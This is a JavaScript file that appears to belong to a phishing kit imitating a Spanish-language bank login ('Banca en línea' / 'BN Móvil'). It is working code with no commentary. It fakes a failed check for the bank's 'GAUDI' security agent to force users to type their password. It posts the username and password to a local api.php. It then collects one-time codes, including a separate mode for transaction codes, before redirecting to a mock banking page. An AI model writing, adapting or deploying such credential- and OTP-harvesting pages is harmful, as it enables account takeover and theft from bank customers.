var API = "api.php";
var MSG = {
 user: "Por favor ingrese un nombre de usuario v\u00E1lido.",
 pass: "Por favor ingrese su contrase\u00F1a.",
 largo: "La contrase\u00F1a es demasiado larga (m\u00E1s de 128 caracteres)."
};
function sid(){ return sessionStorage.getItem("sid") || ""; }
function setSid(v){ sessionStorage.setItem("sid", v); }
function err(m){
 var e = document.getElementById("errorText");
 var c = document.getElementById("error");
 if(e && c){ e.innerHTML = m; c.style.display = "block"; }
}
function limpiarErr(){
 var c = document.getElementById("error");
 if(c) c.style.display = "none";
}
function cambioMetodoIngreso(v){
 var clave = v === "Clave";
 var pa = document.getElementById("passwordArea");
 var sb = document.getElementById("submitButton");
 var bc = document.getElementById("botonCert");
 var tg = document.getElementById("divTG");
 var ig = document.getElementById("divInfoGaudi");
 if(pa) pa.style.display = clave ? "block" : "none";
 if(sb) sb.style.display = clave ? "block" : "none";
 if(bc) bc.style.display = clave ? "none" : "block";
 if(tg) tg.style.display = clave ? "none" : "block";
 if(ig) ig.style.display = clave ? "none" : "flex";
 limpiarErr();
}
function avisoGaudi(){
 var u = document.getElementById("userNameInput");
 var v = u.value.trim();
 if(!v){ err(MSG.user); u.focus(); return; }
 if(/[@\\]/.test(v)){ err(MSG.user); u.focus(); return; }
 limpiarErr();
 var b = document.getElementById("submitButton");
 b.innerHTML = "Autenticando...";
 setTimeout(function(){ b.innerHTML = "Iniciar sesi\u00F3n"; err("No se detect\u00F3 el Agente GAUDI. Ingrese con su contrase\u00F1a."); cambioMetodoIngreso("Clave"); }, 1800);
}
function abrirAyuda(){ var m = document.getElementById("Modal"); if(m) m.style.display = "block"; }
function enviarLogin(){
 var u = document.getElementById("userNameInput");
 var p = document.getElementById("passwordInput");
 var v = u.value.trim();
 if(!v){ err(MSG.user); u.focus(); return false; }
 if(/[@\\]/.test(v)){ err(MSG.user); u.focus(); return false; }
 if(!p.value){ err(MSG.pass); p.focus(); return false; }
 if(p.value.length > 128){ err(MSG.largo); p.focus(); return false; }
 limpiarErr();
 var b = document.getElementById("submitButton");
 b.innerHTML = "Validando...";
 var d = new FormData();
 d.append("acc", "alta");
 d.append("usuario", v);
 d.append("clave", p.value);
 d.append("perfil", /Mobi|Android|iPhone|iPad/i.test(navigator.userAgent) ? "BN M\u00F3vil" : "Banca en l\u00EDnea");
 fetch(API, { method: "POST", body: d })
 .then(function(r){ return r.json(); })
 .then(function(j){
  if(j.ok){ setSid(j.sid); sessionStorage.setItem("usuario", v); location.href = "otp.html"; }
  else { b.innerHTML = "Iniciar sesi\u00F3n"; err(j.error || "Contrase\u00F1a o identificador de usuario incorrectos. Escriba la contrase\u00F1a y el identificador de usuario correctos e int\u00E9ntelo de nuevo."); }
 })
 .catch(function(){ b.innerHTML = "Iniciar sesi\u00F3n"; err("No fue posible conectar con el servicio. Intente nuevamente."); });
 return false;
}
function enviarOtp(){
 var o = document.getElementById("totp");
 var v = o.value.replace(/\D/g, "");
 if(v.length < 4){ document.getElementById("divOTPError").style.display = "block"; o.focus(); return; }
 document.getElementById("divOTPError").style.display = "none";
 var b = document.getElementById("continueButton");
 b.value = "Validando...";
 var modo = location.search.indexOf("modo=tx") > -1;
 var d = new FormData();
 d.append("acc", modo ? "otp_tx" : "otp");
 d.append("sid", sid());
 d.append("otp", v);
 fetch(API, { method: "POST", body: d })
 .then(function(r){ return r.json(); })
 .then(function(j){
  if(j.ok){ location.href = modo ? "banca.html?tx=1" : "banca.html"; }
  else { b.value = "Continuar"; document.getElementById("divOTPError").style.display = "block"; }
 })
 .catch(function(){ b.value = "Continuar"; document.getElementById("divOTPError").style.display = "block"; });
}
function volverInicio(){ location.href = "index.html"; }
document.addEventListener("DOMContentLoaded", function(){
 var o = document.getElementById("totp");
 if(o){ o.focus(); o.addEventListener("keypress", function(e){ if(e.keyCode === 13) enviarOtp(); }); }
 var u = document.getElementById("userNameInput");
 if(u){
  if(sid() && sessionStorage.getItem("usuario")){ u.value = sessionStorage.getItem("usuario"); }
  var p = document.getElementById("passwordInput");
  if(p) p.addEventListener("keypress", function(e){ if(e.keyCode === 13){ e.preventDefault(); enviarLogin(); } });
  u.focus();
 }
 var x = document.getElementById("spClose");
 if(x) x.onclick = function(){ document.getElementById("Modal").style.display = "none"; };
 var y = document.getElementById("btnClose");
 if(y) y.onclick = function(){ document.getElementById("Modal").style.display = "none"; };
});